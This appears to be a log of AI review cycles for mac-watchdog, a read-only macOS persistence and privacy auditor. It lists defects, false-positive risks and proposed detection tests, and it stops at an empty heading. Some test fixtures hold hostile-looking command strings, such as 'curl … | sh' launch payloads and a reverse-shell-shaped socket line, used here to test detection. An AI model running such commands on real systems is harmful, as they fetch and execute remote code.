# Reprompt cycles (7, last Neon)
Sequence: Opus, Carbon, Fable, Opus, Carbon, Fable, Neon. Append-only.
Carbon/Neon via Gemini require browser/sign-in; agy CLI: "Please sign in to view available models" Dec 24. Those cycles are BLOCKED pending parent browser run, not fabricated.
Anneal: cargo-anneal 0.2.0-alpha.18, setup fails invalid peer certificate UnknownIssuer downloading toolchain. No TLS bypass. Rust scalar kernels tested, proof scaffold in rust/proof, verification NOT claimed.
# Cycle 1 (Opus): Mac Watchdog

**Status:** This is a review by reading only. Python, pytest, cargo, the shared-memory brief and the skills search were all blocked by approvals, so the tests below have not been run. No repo files were changed. I saw this cycle's message and `REPROMPT-CYCLES.md`, not the original build prompt.

## Why it looks "not built"

Most of v0.1 exists: `lsof`, launchd, TCC, cron, baseline diff and Rust kernels. **The Anneal cert is not what blocks the watchdog**, because Python never calls the Rust crate. The gaps trace back to what the prompt left out:

| Missing from prompt | Result |
|---|---|
| Target host | Built on Linux, with no captured macOS output as fixtures |
| What a failed check means | `run()` returns `""` on any error, so a failed check looks clean (`core.py:21`) |
| List of persistence surfaces | README mentions Login Items, but nothing collects them |
| Severity policy | Path substrings and a five-name list produce "high" |
| Role of Rust | Severity logic exists twice, unconnected |
| Property to prove | `Spec.lean` says `property := True` and `Proof.lean` has a hole, so a pass would prove nothing useful |

## Rewritten prompt

```text
Harden mac-watchdog, a read-only macOS auditor (Python 3.10+, stdlib only).

HOST: Development is on Linux; the target is macOS. Parsers are pure functions
tested on fixtures. Label macOS behaviour not confirmed on a real Mac UNVERIFIED.

NEVER: write outside stdout, kill, delete, change settings, use the network,
request sudo, or bypass TLS.

COLLECT: TCP established + listening, UDP; LaunchAgents/Daemons; cron; TCC;
Login Items/background items if readable without root, otherwise report skipped.

COVERAGE: Each collector returns {status: ok|partial|failed|unsupported, reason, rows}.
If any is not ok, the report starts with INCOMPLETE and names the blind spots.
Never print "no findings" for a check that did not run.

SEVERITY: high needs two independent signals (e.g. temp path + invalid
signature). A name match alone is never high. Each finding states its evidence,
a likely benign explanation, and one safe verification step.

INPUT IS HOSTILE: Plists, labels and process names may be attacker-controlled.
One bad file must not stop the audit. Escape control characters on output.

RUST/ANNEAL: Optional; must not block the Python tool. Claim "verified" only with
a non-trivial spec, no holes, and a passing run.

DONE: Each bug has a test that failed first. Paste real test output. List what
was not run. Ask before commit or push.
```

## Result: concrete improvements

**P0: wrong or missing results**
1. **Baseline diff is never shown.** `markdown()` ignores `report["diff"]`, so the README's `--baseline` command prints no diff without `--json`. Render it.
2. **Failed checks look clean.** Add coverage status. TCC errors are also swallowed (`core.py:87`).
3. **One plist can crash the audit.** A valid plist whose root is a list fails at `data.get` (`core.py:61`), outside the `try`. The TCC `exists()` call (`core.py:81`) is also unguarded and may raise if access is denied.
4. **The wrong executable is checked.** launchd prefers `Program`, but the code prefers `ProgramArguments[0]`. Payloads such as `/bin/bash -c /tmp/evil` are missed too. Check `Program` and all arguments.
5. **The diff misses payload swaps.** It compares only label and program. Add arguments, plist hash and cron.

**P1: coverage and trust**

6. `run_at_load` is collected but never used. Flag it when the program is in a hidden or user-writable path.
7. `immutable=1` makes SQLite ignore the WAL, so recent TCC grants can be missed. Try `mode=ro` first, and mark any immutable fallback as possibly stale.
8. Skipping every `com.apple.*` TCC client hides Terminal with Full Disk Access. Show it as low.
9. Add a local `codesign` check. It is the best single way to cut false positives.
10. Exit code 2 means both "high finding" and "bad arguments". Use 0 clean, 1 high, 2 usage, 3 incomplete.

**P2: hygiene**

11. Add `.gitignore` for `rust/target/` and `__pycache__/` before the first commit.
12. Keep Rust experimental. `risk_score` has only 16 inputs, so an exhaustive test covers it without Anneal.
13. For the cert, identify who issued the one being rejected. If it is a proxy CA, have its owner add it to the trust store. Do not bypass TLS.

## False positive risks

| Rule | Benign trigger | Fix |
|---|---|---|
| Name list + `lsof` 9-character truncation | The MacUpdater app becomes `macupdate`: **high** | Use `lsof +c 0`; name alone is at most low |
| Name match with unknown path | `ps` failed or the process exited: **high** | Report as partial coverage |
| `/tmp/` anywhere in path | `/Users/u/code/tmp/tool` | Match real temp roots only |
| `/.cache/`, `/Users/Shared/` | Developer tools, game launchers | Require a bad signature as well |
| Any non-Apple KeepAlive | Most updaters, VPN and backup agents | Group by signer; highlight only new items |
| Any third-party TCC grant | Zoom with camera access | Inventory first; flag new grants |
| Rust: KeepAlive + privacy + network = 50 | Remote support or backup app: **high** | Require an unusual path or bad signature |

The opposite risk matters too: malware with an ordinary name in `~/Library/` currently gets at most a low finding, and none without KeepAlive.

## Tests

I expect all of these Python tests to fail on the current code. Save as `tests/test_cycle1.py`:

```python
import json, plistlib
from mac_watchdog import cli, core

def items(tmp_path, obj):
    d = tmp_path / "LaunchAgents"; d.mkdir()
    (d / "x.plist").write_bytes(plistlib.dumps(obj))
    return core.launch_items(home=tmp_path)

def has_high(findings): return any(f.severity == "high" for f in findings)

def test_non_dict_plist_does_not_crash(tmp_path):
    assert items(tmp_path, ["a"])[0]["parse_error"]

def test_program_key_wins(tmp_path):
    assert has_high(core.persistence_findings(items(tmp_path,
        {"Label": "x", "Program": "/tmp/evil", "ProgramArguments": ["/usr/libexec/ok"]})))

def test_payload_behind_shell(tmp_path):
    assert has_high(core.persistence_findings(items(tmp_path,
        {"Label": "x", "ProgramArguments": ["/bin/bash", "-c", "/tmp/evil"]})))

def test_project_tmp_dir_not_high(tmp_path):
    assert not has_high(core.persistence_findings(items(tmp_path,
        {"Label": "x", "ProgramArguments": ["/Users/u/code/tmp/tool"]})))

def test_name_alone_not_high():
    row = {"command": "updaterd", "pid": 1, "user": "u", "name": "n"}
    path = "/Applications/Foo.app/Contents/MacOS/updaterd"
    assert not has_high(core.network_findings([row], {1: path}))

def test_diff_sees_changed_args():
    def rep(arg): return {"tcc_grants": [], "launch_items": [
        {"label": "x", "program": "/bin/bash", "args": ["/bin/bash", arg]}]}
    assert core.diff_baseline(rep("/ok"), rep("/tmp/evil"))["new_launch_items"]

def test_baseline_diff_is_printed(tmp_path, monkeypatch, capsys):
    base = tmp_path / "b.json"
    base.write_text(json.dumps({"launch_items": [], "tcc_grants": []}))
    monkeypatch.setattr(cli, "audit", lambda: {"baseline_id": "z", "findings": [],
        "tcc_grants": [], "launch_items": [{"label": "NEWITEM", "program": "/x"}]})
    cli.main(["--baseline", str(base)])
    assert "NEWITEM" in capsys.readouterr().out

def test_failed_collectors_say_incomplete(monkeypatch):
    def boom(*a, **k): raise FileNotFoundError
    monkeypatch.setattr(core.subprocess, "run", boom)
    assert "INCOMPLETE" in core.markdown(core.audit())
```

Add this inside the `tests` module in `rust/src/lib.rs`. It should pass now, and it records the 50-point false positive:

```rust
#[test] fn risk_score_exhaustive() {
    for b in 0u8..16 {
        let (p, k, g, n) = (b & 1 != 0, b & 2 != 0, b & 4 != 0, b & 8 != 0);
        let s = risk_score(p, k, g, n);
        assert_eq!(s, 50 * p as u32 + 10 * k as u32 + 25 * g as u32 + 15 * n as u32);
        assert_eq!(severity(s) == 2, p || (k && g && n));
    }
}
```

**Needs a real Mac:** `lsof` and `ps` fixtures, TCC access with and without Full Disk Access, whether `ps comm` can be spoofed, and Login Items access without root.

## Next

1. Run the Python tests and confirm they fail.
2. Fix P0 items 1–5, one at a time.
3. Capture sanitized fixtures on a Mac before tuning severity.

**Open decision:** keep the Rust crate as an experiment or remove it. I recommend keeping it outside the release path until it has a real spec.
# Cycle 4 (Opus): Mac watchdog, 2026-12-24

**Status:** review only; I changed no files. This session refused to run Python, copy files to scratch, search the web or read shared memory. The code findings come from reading the source, and the tests below have not been run. Items marked † are macOS behaviour from memory, so confirm them on a Mac.

## Why it wasn't built
v0.1 does exist (`core.py`, CLI, 6 Python tests, Rust kernels). The hardening is what's missing.

- **The prompt was a list of topics.** It had no action, target files, "done when", false positive limit or build-versus-advise instruction.
- **There was no permission to run anything.** That blocked this run. The cycle 1, 3 and 6 outputs and `.err` files are 0 bytes, so their cause is unknown.
- **The platform wasn't stated.** The host is Linux, so macOS checks need fixtures plus one real Mac run.
- **The Anneal cert isn't the only blocker.** `Spec.lean` sets `property := fun _ => True`, and `Proof.lean` still has an `exact ?_` hole. Fixing TLS alone would prove nothing useful.

## Rewritten prompt
```text
Harden mac-watchdog in ~/workspace/mac-watchdog. Edit the code; don't just advise.

Preflight: run `python3 -m pytest -q tests`. If it's refused, stop and say so first.

Context: read-only macOS auditor (lsof, launchd plists, TCC, cron). The host is
Linux, so test with fixtures and list what still needs a real Mac.

For each row of "Improvements" in docs/cycle-4-opus.md, in order: write a failing
test, make the smallest fix, rerun all tests.

Rules:
- The tool never kills, deletes, uploads or changes settings. No new dependencies.
- A check that couldn't run is reported as NOT CHECKED, never as clean.
- "High" needs evidence of location or signature, never a name alone.
- Every new rule gets one malicious and one benign fixture.
- Rust: test all 16 risk_score inputs and the severity boundaries. Don't claim
  formal verification. Don't bypass TLS.
- Don't commit or push.

Done when: all tests pass, benign fixtures give zero highs, and the README
matches actual behaviour.
Report: test output, files changed, what needs a Mac, open risks.
```
Launch it with permissions, for example: `--allowedTools "Edit" "Write" "Bash(python3 -m pytest:*)" "Bash(cargo test:*)"`

## Improvements, in order
Paths are under `src/mac_watchdog/`.

| # | Problem | Fix |
|---|---|---|
| 1 | Failed checks look clean: errors are swallowed (`core.py:21`, `:87`), then it prints "No findings" and exits 0 | Add a `coverage` list and print `NOT CHECKED: <check> (<reason>)` |
| 2 | `--baseline` shows nothing in the default output: `markdown()` ignores `diff` (`cli.py:8-9`) | Render the diff |
| 3 | `ProgramArguments[0]` is used over `Program` (`core.py:61`), but launchd runs `Program`†, so malware can show a harmless path | Prefer `Program` |
| 4 | `/bin/sh -c /tmp/x` is judged only as `/bin/sh` (`core.py:68-73`) | For interpreters, inspect the arguments too; rate as medium |
| 5 | A plist whose root is a list crashes the whole audit (`core.py:61` is outside the `try`) | Check types and report it as unreadable |
| 6 | The diff ignores changed arguments and cron (`core.py:109-111`) | Add both, plus a hash of the program file |
| 7 | All `com.apple.*` TCC clients are hidden (`core.py:91`), including Terminal, whose Full Disk Access extends to what runs in it† | Always report Terminal; verify other Apple claims by signature |
| 8 | `ps comm` can show a process-chosen name† (`core.py:46`) | Get the real path from `proc_pidpath` |
| 9 | Exit code 2 means both "high finding" and "bad flag" (`cli.py:10`) | Use a different code for findings |
| 10 | Labels go into the report raw, so a newline can forge a finding (`core.py:115`) | Escape newlines, backticks and control characters |

**Later:** listening ports, UDP, and Login Items/background tasks. The README cites Login Items as inspiration, but nothing checks them.

**Rust/Anneal:** Python never calls the kernels, so wire them in or drop them. The 16-case test fully covers `risk_score`. For the cert, find out who issued the one being presented, then retry on a network without TLS interception. Write a real `property` before retrying the proof.

## False positive risks
| Trigger | Innocent cause | Mitigation |
|---|---|---|
| Name such as `helperd` or `agentd` is high even with an unknown path | Vendor helpers | Medium at most without location or signature evidence |
| `/tmp/` anywhere in the path | `~/src/tmp/` dev builds | Match only real temp roots: `/tmp`, `/private/tmp`, `/var/tmp` |
| `/Users/Shared/` | Some game installs† | Medium if validly signed |
| Every non-Apple TCC grant is medium | Zoom, Slack, OBS | List as inventory; alert only on new grants |
| KeepAlive items | Most updaters | Alert only when new or changed |
| Fix 4 | `sh -c "job > /tmp/job.log"` | Keep at medium and show the full command |
| Fix 1 | `lsof` exits 1 on no matches; `crontab` errors when there is no crontab | Treat both as "checked, empty" |

## Tests
By reading, all of these should fail on the current code. Save as `tests/test_hardening.py`.

```python
import json, plistlib, sys
sys.path.insert(0, "src")
from mac_watchdog import cli, core

def load(tmp_path, data):
    d = tmp_path / "LaunchAgents"; d.mkdir()
    (d / "x.plist").write_bytes(plistlib.dumps(data))
    return core.launch_items(home=tmp_path)

def test_program_beats_arguments(tmp_path):
    items = load(tmp_path, {"Label": "x", "Program": "/tmp/x",
                            "ProgramArguments": ["/usr/libexec/ok"]})
    assert core.persistence_findings(items)

def test_interpreter_payload(tmp_path):
    items = load(tmp_path, {"Label": "x", "RunAtLoad": True,
                            "ProgramArguments": ["/bin/sh", "-c", "/tmp/x"]})
    assert core.persistence_findings(items)

def test_list_root_plist_does_not_crash(tmp_path):
    assert load(tmp_path, ["bad"])[0]["parse_error"]

def test_plist_listed_once(tmp_path):  # home= maps two dirs to one folder
    assert len(load(tmp_path, {"Label": "x", "ProgramArguments": ["/opt/x"]})) == 1

def test_diff_sees_changed_args():
    def rep(a):
        return {"launch_items": [{"label": "x", "program": "/bin/sh", "args": [a]}]}
    assert core.diff_baseline(rep("a"), rep("b"))["new_launch_items"]

def test_default_output_shows_diff(tmp_path, monkeypatch, capsys):
    new = {"baseline_id": "b", "findings": [], "tcc_grants": [], "cron": [],
           "launch_items": [{"label": "new.agent", "program": "/opt/x", "args": []}]}
    old = tmp_path / "old.json"
    old.write_text(json.dumps({"launch_items": [], "tcc_grants": []}))
    monkeypatch.setattr(cli, "audit", lambda: new)
    cli.main(["--baseline", str(old)])
    assert "new.agent" in capsys.readouterr().out

def test_missing_tool_is_not_clean(monkeypatch):
    def missing(*a, **k): raise FileNotFoundError("lsof")
    monkeypatch.setattr(core.subprocess, "run", missing)
    monkeypatch.setattr(core, "launch_items", lambda: [])
    monkeypatch.setattr(core, "tcc_grants", lambda: [])
    assert "NOT CHECKED" in core.markdown(core.audit())

def test_terminal_full_disk_access_reported():
    assert core.tcc_findings([{"service": "Full Disk Access",
                               "client": "com.apple.Terminal", "db": "x"}])

def test_dev_tmp_folder_not_flagged():
    row = {"command": "server", "pid": 9, "name": "x"}
    assert not core.network_findings([row], {9: "/Users/u/src/tmp/server"})
```

**Needs a real Mac:** TCC with and without Full Disk Access, `lsof` with and without root, and a false positive count on a known-clean machine.

**Next:** run the rewritten prompt with those permissions, starting with rows 1–3. They cause false "clean" results or hide changes.
## Cycle 3: Fable 5.2 (Dec 24, 2026)

**Static review only.** This session declined `pytest`, `python3 -c`, `cargo` and the shared-memory brief, so nothing was executed and no files were changed. Every RED label below comes from reading the code. Tags: **R** = read at file:line, **M** = macOS behaviour from memory, unconfirmed on a Mac.

### 1. What the prompt is missing

| Missing | Effect seen in the repo |
|---|---|
| Threat model: adversary picks names, bundle IDs, plist contents, `$PATH` | Detection leans on a 5-name denylist and a `com.apple.` prefix, both attacker-chosen |
| Run conditions: macOS versions, user or root, Full Disk Access or not | An unreadable probe returns empty, which reads as clean |
| Ground truth and a false-positive budget | 6 synthetic tests and no real macOS captures; the build host is `x86_64-unknown-linux-gnu` |
| "Read-only" as a testable invariant | Nothing enforces it; tools resolve through `$PATH` |
| What the Rust kernel owns and which property to prove | Python never calls it; `Spec.lean` states `True` |
| A fallback when a tool is blocked | The Anneal block ended the verification track |
| Prior-cycle input and execution rights | `cycle-1-opus.md` is 0 bytes; this cycle cannot run tests |

### 2. Why not built

- **Anneal verification.** The toolchain download fails TLS (UnknownIssuer), so `cargo anneal` never ran. Fixing the certificate would still certify nothing, for three reasons:
  - `Spec.lean:15-16` specifies `True`.
  - `Proof.lean:15-16` is a placeholder hole.
  - No Python code calls the kernel.
- **Login Items.** The README names them, but there is no check.
- **PID verification.** It is a `ps comm` join only (`core.py:44-49`), with no kernel path and no code signature.
- **Cycles 2, 5, 7.** Carbon and Neon need a browser sign-in.
- **Real-Mac validation.** No fixture from a Mac exists, so no false-positive rate can be stated.

### 3. Rewritten prompt

```text
ROLE  macOS detection engineer reviewing mac-watchdog (read-only auditor). Cycle N of 7.
      Append to docs/REPROMPT-CYCLES.md; never rewrite earlier cycles.
READ  src/mac_watchdog/core.py, cli.py, tests/test_core.py, rust/src/lib.rs, rust/proof/*.lean,
      README.md, earlier cycle sections. Cite file:line for every claim.
THREAT MODEL  Commodity RAT, stalkerware or adware on a personal Mac, macOS 13-15. Tool runs as
      the logged-in user, with and without Full Disk Access and sudo. The adversary chooses
      process names, bundle IDs, plist contents and paths, and can edit $PATH and the baseline
      file. Kernel and firmware implants are out of scope.
INVARIANTS (one test each)
  1 Read-only: subprocess argv from an absolute-path allowlist; no writes, no network; SQLite mode=ro.
  2 No false clean: each probe reports ok | unreadable | failed with a reason; a degraded run
    never prints "No findings" and exits 3.
  3 No crash on hostile input: any plist, lsof line, TCC row or baseline yields a finding or a note.
  4 Attacker-chosen strings never lower severity and are escaped before printing.
TASKS, in order
  A Defects in current code, each with a minimal failing test.
  B False negatives: persistence and grants the tool cannot see, ranked by prevalence.
  C False positives: per rule, name the legitimate software that trips it. Budget on a clean
    developer Mac: 0 high, at most 5 medium.
  D Rust kernel: name the Python decision it owns, then wire it or delete it. State bound,
    monotonicity and exact-sum properties; prove finite domains by exhaustive enumeration.
    Anneal is blocked by TLS UnknownIssuer: no TLS bypass, no verification claim.
  E Specify a capture script the user runs on a real Mac (lsof -F, ps, plists, TCC rows, redacted).
EVIDENCE  Tag each claim RUN (command and output), READ (file:line) or RECALLED (needs a Mac).
      If you cannot execute tests, say so in the first line. Blocked is reported as blocked.
OUTPUT  Markdown under "## Cycle N: <model>", at most 120 lines: improvements table
      (priority | file:line | change | test), FP table (rule | who trips it | fix),
      runnable tests, open questions.
```

### 4. Run: concrete improvements

| P | Where | Defect and change | Test |
|---|---|---|---|
| 0 | `core.py:17-21`, `:87` | **R** `run()` returns `""` on any failure and TCC errors are swallowed, so a Mac without Full Disk Access reports zero privacy findings. Add per-probe status, `report["coverage"]`, an INCOMPLETE banner and exit 3. | `test_failed_probes_are_not_clean`, `test_tcc_unreadable_is_surfaced` |
| 0 | `core.py:61-62`, `:71` | **R** One hostile plist kills the audit: a non-dict root raises AttributeError, dict `ProgramArguments` raises KeyError, a non-string arg raises TypeError. Validate types and report malformed as medium. | `test_hostile_plist_never_crashes` |
| 0 | `core.py:68-74` | **R** Only `args[0]` is inspected. `/bin/sh -c "curl … \| sh"` with RunAtLoad gets no finding. Scan all args; flag interpreter plus `-c`, `-e` or a script in a writable path. | `test_interpreter_launchers_flagged` |
| 0 | `core.py:91` | **R** A `com.apple.` client is hidden, yet bundle IDs are self-declared. Read `client_type`, `csreq`, `last_modified`; suppress only when the requirement decodes to `anchor apple` (**M**: `/usr/bin/csreq -r- -t`). | `test_tcc_apple_prefix_is_not_trust` |
| 0 | `core.py:46`, `:94`, `:101` | **R** `ps`, `lsof`, `crontab` resolve through `$PATH`. Use `/bin/ps`, `/usr/sbin/lsof`, `/usr/bin/crontab` and a fixed env. | `test_read_only_absolute_allowlist` |
| 1 | `core.py:108-111`, `:113-117` | **R** The diff keys on (label, program), so a changed payload in args is invisible and cron is not diffed. `markdown()` never prints the diff, so `--baseline` without `--json` shows nothing. | `test_diff_sees_arg_and_cron_changes`, `test_markdown_shows_diff` |
| 1 | `core.py:40`, `:71` | **R** Path rules are substring matches. Anchor them and add `/private/var/folders/` (**M**: the real `$TMPDIR`). | `test_path_rules_are_anchored` |
| 1 | `core.py:54` | **R** `home=` maps both LaunchAgents dirs to one folder, so every item is returned twice. | `test_no_duplicate_items` |
| 1 | `core.py:113-117` | **R** Labels and paths print raw. Escape sequences from a binary plist can erase a finding on screen. Escape control characters and backticks. | `test_report_strips_terminal_escapes` |
| 1 | `core.py:31-42` | **R** A shell holding an established TCP socket (reverse-shell shape) is not flagged. | `test_shell_holding_tcp_socket_flagged` |
| 1 | `core.py:10` | **M** Input Monitoring (`kTCCServiceListenEvent`, the keylogging grant) is absent. Add it with `kTCCServicePostEvent` and `kTCCServiceAppleEvents`. | fixture row |
| 2 | `core.py:44-49`, `:101` | **M** `ps comm` can be a relative path, and non-root `lsof` sees only the user's own processes. Use `proc_pidpath`, `lsof -F`, add `-sTCP:LISTEN`, record euid in coverage. | needs Mac fixture |
| 2 | new | **M** Unseen persistence: Login Items (`sfltool dumpbtm`), in-bundle `Contents/Library/LaunchAgents`, `~/.ssh/authorized_keys`, shell rc files, configuration profiles. | needs Mac fixture |
| 2 | `lib.rs:8`, `Spec.lean:15-16` | **R** The clamp is unreachable (maximum sum is 100) and the kernel is unused. Mirror `risk_score` in Python against one shared 16-row table, or delete the crate. Replace `True` before any Anneal claim. | Rust tests below |
| 2 | `cli.py:6-8` | **R** No `darwin` guard, a missing baseline file gives a traceback, and the stored `baseline_id` is never rechecked. | n/a |

### 5. False positive risks

| Rule | Who trips it | Fix |
|---|---|---|
| Every non-Apple TCC grant is medium (`core.py:91`) | Zoom, Chrome, Teams, terminals, backup tools: likely dozens of mediums on a normal Mac | Tier by service (Mic and Camera low); alert on baseline diff and recent `last_modified` |
| KeepAlive is low (`:73`); `/bin/` and `/usr/bin/` are not in `APPLE_PREFIXES` (`:7`) | Docker, Tailscale, vendor updaters, any job launched through `/bin/sh` | Collapse to one info line with Team ID |
| `/tmp/` substring is high (`:40`, `:71`) | Any `…/tmp/…` project dir; Bazel output under `/private/var/tmp/_bazel_*` (**M**) | Anchored prefixes; medium unless also persistent |
| `/.cache/` and `/Users/Shared/` are high (`:40`) | Puppeteer's Chrome in `~/.cache/puppeteer`; Epic Games in `/Users/Shared` (**M**) | Medium, then check signature |
| Name denylist with unknown path is high (`:38`) | A process that starts after `ps` but before `lsof` has no path (`:101` runs `ps` first) | Resolve the path per PID after lsof; unknown path is a coverage note |
| "Unreadable launch plist" (`:70`) | Root-only plists read as a normal user are reported as malformed | Separate permission-denied from parse error |
| Cron count (`:94`) | `PATH=` and `MAILTO=` lines and indented comments count as entries | Parse schedule lines only |
| Baseline diff | TCC unreadable at baseline and readable now makes every grant "new" | Compare only probes that were ok in both runs |

The fixes add their own risks: a temp-dir rule will catch app-translocated apps and updaters, and unverified `com.apple.*` clients will show until `csreq` decoding works.

### 6. Tests (unrun)

`tests/test_cycle3.py`: 12 functions, 16 cases, all RED against current code by reading. Fix 4 replaces the second assert of the existing `test_tcc`. `core.audit()` reads the real launch directories when run on a Mac.

```python
import plistlib, sys, pytest
sys.path.insert(0, "src")
from mac_watchdog import core
from mac_watchdog.core import *

def _home(tmp_path, obj):
    d = tmp_path / "LaunchAgents"; d.mkdir(); (d / "x.plist").write_bytes(plistlib.dumps(obj)); return tmp_path

def test_no_duplicate_items(tmp_path):
    assert len(launch_items(home=_home(tmp_path, {"Label": "x", "ProgramArguments": ["/usr/bin/true"]}))) == 1

@pytest.mark.parametrize("obj", [["not", "a", "dict"], {"ProgramArguments": {"a": 1}}, {"ProgramArguments": [123]}])
def test_hostile_plist_never_crashes(tmp_path, obj):
    persistence_findings(launch_items(home=_home(tmp_path, obj)))

@pytest.mark.parametrize("args", [["/bin/sh", "-c", "curl -s http://x/p | sh"],
    ["/usr/bin/python3", "/tmp/.x.py"], ["/usr/bin/osascript", "-e", 'do shell script "x"']])
def test_interpreter_launchers_flagged(args):
    f = persistence_findings([{"path": "p", "label": "l", "program": args[0], "args": args, "run_at_load": True, "keep_alive": False}])
    assert f and f[0].severity in ("medium", "high")

def test_path_rules_are_anchored():
    row = lambda pid: [{"command": "node", "pid": pid, "user": "u", "name": "x"}]
    assert not network_findings(row(1), {1: "/Users/u/code/tmp/server"})
    assert network_findings(row(2), {2: "/private/var/folders/ab/cd/T/x"})

def test_shell_holding_tcp_socket_flagged():
    assert network_findings([{"command": "bash", "pid": 9, "user": "u", "name": "10.0.0.5:50000->203.0.113.7:4444 (ESTABLISHED)"}], {9: "/bin/bash"})

def test_tcc_apple_prefix_is_not_trust():
    assert tcc_findings([{"service": "Full Disk Access", "client": "com.apple.updater.helper", "db": "x"}])

def test_tcc_unreadable_is_surfaced(tmp_path):
    bad = tmp_path / "TCC.db"; bad.write_bytes(b"junk")
    grants, status = tcc_grants([str(bad)])
    assert grants == [] and status[str(bad)] != "ok"

def test_failed_probes_are_not_clean(monkeypatch):
    def boom(cmd, **k): raise FileNotFoundError(cmd[0])
    monkeypatch.setattr(core.subprocess, "run", boom); r = core.audit()
    assert r["coverage"]["lsof"] != "ok" and "INCOMPLETE" in core.markdown(r)

def test_read_only_absolute_allowlist(monkeypatch):
    seen = []
    def rec(cmd, **k): seen.append(list(cmd)); return type("P", (), {"stdout": "", "stderr": "", "returncode": 0})()
    monkeypatch.setattr(core.subprocess, "run", rec); core.audit()
    assert seen and {c[0] for c in seen} <= {"/bin/ps", "/usr/sbin/lsof", "/usr/bin/crontab"}
    assert all(c[1:] == ["-l"] for c in seen if c[0] == "/usr/bin/crontab")

def test_diff_sees_arg_and_cron_changes():
    a = {"label": "x", "program": "/bin/sh", "args": ["/bin/sh", "-c", "true"]}; b = dict(a, args=["/bin/sh", "-c", "curl x | sh"])
    d = diff_baseline({"launch_items": [a], "tcc_grants": [], "cron": []},
                      {"launch_items": [b], "tcc_grants": [], "cron": ["* * * * * /tmp/x"]})
    assert d["new_launch_items"] and d["new_cron"]

def test_markdown_shows_diff():
    r = {"baseline_id": "b", "findings": [], "coverage": {}, "diff": {"new_launch_items": [("evil", "/tmp/x")], "new_tcc_grants": []}}
    assert "evil" in markdown(r)

def test_report_strips_terminal_escapes():
    f = persistence_findings([{"path": "p", "label": "x\x1b[2K\x1b[1A", "program": "/tmp/x", "args": ["/tmp/x"]}])
    assert f and "\x1b" not in markdown({"baseline_id": "b", "coverage": {}, "findings": [x.dict() for x in f]})
```

Rust, inside `mod tests` in `rust/src/lib.rs`. These should pass on the current kernel. The first is a proof by enumeration of the 16-input domain and needs no Anneal.

```rust
#[test] fn risk_score_exhaustive() {
    let f = |m: u32| risk_score(m & 1 != 0, m & 2 != 0, m & 4 != 0, m & 8 != 0);
    for m in 0..16u32 {
        let s = f(m);
        assert_eq!(s, 50 * (m & 1) + 10 * ((m >> 1) & 1) + 25 * ((m >> 2) & 1) + 15 * ((m >> 3) & 1));
        assert!(s <= 100);                                    // the clamp at lib.rs:8 is dead code
        for bit in 0..4 { assert!(f(m | (1 << bit)) >= s); }  // monotone in every flag
        if m & 1 != 0 { assert_eq!(severity(s), 2); }         // unusual path alone is high
    }
}
#[test] fn severity_boundaries() {
    for (s, want) in [(0u32, 0u32), (24, 0), (25, 1), (49, 1), (50, 2), (100, 2), (u32::MAX, 2)] { assert_eq!(severity(s), want); }
}
#[test] fn cap_is_min_of_sum_and_cap() {
    for (a, b, c) in [(0u32, 0u32, 0u32), (90, 90, 100), (1, 2, 100), (5, 6, 0), (u32::MAX, 1, 100), (u32::MAX, u32::MAX, u32::MAX)] {
        let r = saturating_add_cap(a, b, c);
        assert_eq!(r as u64, (a as u64 + b as u64).min(c as u64));
        assert_eq!(r, saturating_add_cap(b, a, c));
    }
}
```

### 7. Open questions

1. Should the tool expect sudo and Full Disk Access, or run degraded and say so? Granting Full Disk Access to a terminal extends it to everything launched from that terminal.
2. Wire the Rust kernel into Python severity, or delete it? I would wire it, because monotone severity is the one property an Anneal proof could mean something for.
3. Can you run a capture script on a real Mac? Every **M** row and the false-positive budget stay unconfirmed until then.

Not done this cycle: the shared-memory brief and summary entry (declined), the skill-finder search (not attempted), and any test execution.

## Cycle 2 Carbon BLOCKED browser/sign-in
## Cycle 5 Carbon BLOCKED
## Cycle 7 Neon BLOCKED last, pending parent browser
## Cycle 6: Fable 5.2 (Dec 24, 2026)

**Status: review only, nothing applied or executed.** This session refused file writes and every run command (`python3`, `pytest`, `cargo`, `npx`), so the fixes below are a change list, not a diff, and the tests are specified, not run. Everything is from reading `core.py`, `cli.py`, `test_core.py`, `lib.rs`, `Spec.lean` and `Proof.lean`. Cycle docs 1, 3 and 4 and all `.err` files are 0 bytes, so there was no earlier cycle output to build on.

### 1. What the prompt was missing, and why things were not built

| Missing from the prompt | What did not get built as a result |
|---|---|
| Permission to edit and run tests | "Run it" can only be a review; no test receipts this cycle |
| Output contract (file, length, what to do on failure) | Cycles 1, 3, 4 left 0-byte docs with empty `.err`; nothing carried forward |
| Definition of done | 6 tests exist; crash paths, CLI, cron, TCC DB reading and markdown are untested |
| Real macOS fixtures (`lsof`, `ps`, TCC schema); a Mac to run on | Parsers never checked against real output; on a non-Mac the tool prints a clean-looking report because `run()` hides missing tools |
| A contract for "Rust scalar" | `risk_score` in `lib.rs` is never called from Python; it is dead code |
| A fallback and property list for "Anneal cert blocked" | `Spec.lean` property is `True`, so it would prove nothing even with the cert fixed; `Proof.lean` has an open hole |
| False-positive budget and known-good software list | A process name alone (`helperd`, `agentd`) fires `high` |

### 2. Rewritten prompt

```text
Repo: ~/workspace/mac-watchdog. Read-only macOS auditor: Python in src/mac_watchdog, Rust
kernel in rust/src/lib.rs, Anneal scaffold in rust/proof. Cycle 6 of 7.
Read first: docs/REPROMPT-CYCLES.md, core.py, cli.py, tests/test_core.py, rust/src/lib.rs.
Session must allow repo edits, `python3 -m pytest -q`, and
`cargo test --manifest-path rust/Cargo.toml`. If any is refused, say so on line 1 and
deliver the same content as an unapplied change list.
Goal: harder to evade, impossible to crash from attacker-writable input, honest about what
it did not check. Stay read-only: no kill, delete, upload, settings change, or writes
outside a temp dir.
Order of work:
1. Evasion: Program vs ProgramArguments, interpreter and inline payloads, path
   normalisation (/private, case, ..), TCC Input Monitoring and legacy schema, baseline
   diff of changed and removed items.
2. Crash/hang: non-dict plist, non-string fields, FIFO or oversized plist, undecodable
   tool output, bad --baseline.
3. Honesty: every check reports ok / partial / skipped / error with a reason; tools run
   by absolute path; a report with gaps says so.
4. Noise: one network finding per process; name-only match is never high; name each
   remaining false-positive source with a real product.
5. Kernel: Python uses the same scoring as lib.rs, both pinned to one shared 16-row
   table; state the properties; exhaustive tests stand in for Anneal while
   `cargo anneal setup` fails with UnknownIssuer. No TLS bypass, no verification claim,
   no edits to Spec.lean/Proof.lean without the toolchain.
Rules: one regression test per bug, written first; no network; no commit. Mark every
claim about real macOS behaviour as unverified until run on a Mac.
Done when: both test commands pass with their last lines quoted, and each fix cites
file:line.
Output: markdown ready to append to docs/REPROMPT-CYCLES.md, max 120 lines: status line,
changes table, false-positive table, tests table, blocked list.
```

### 3. Run of that prompt

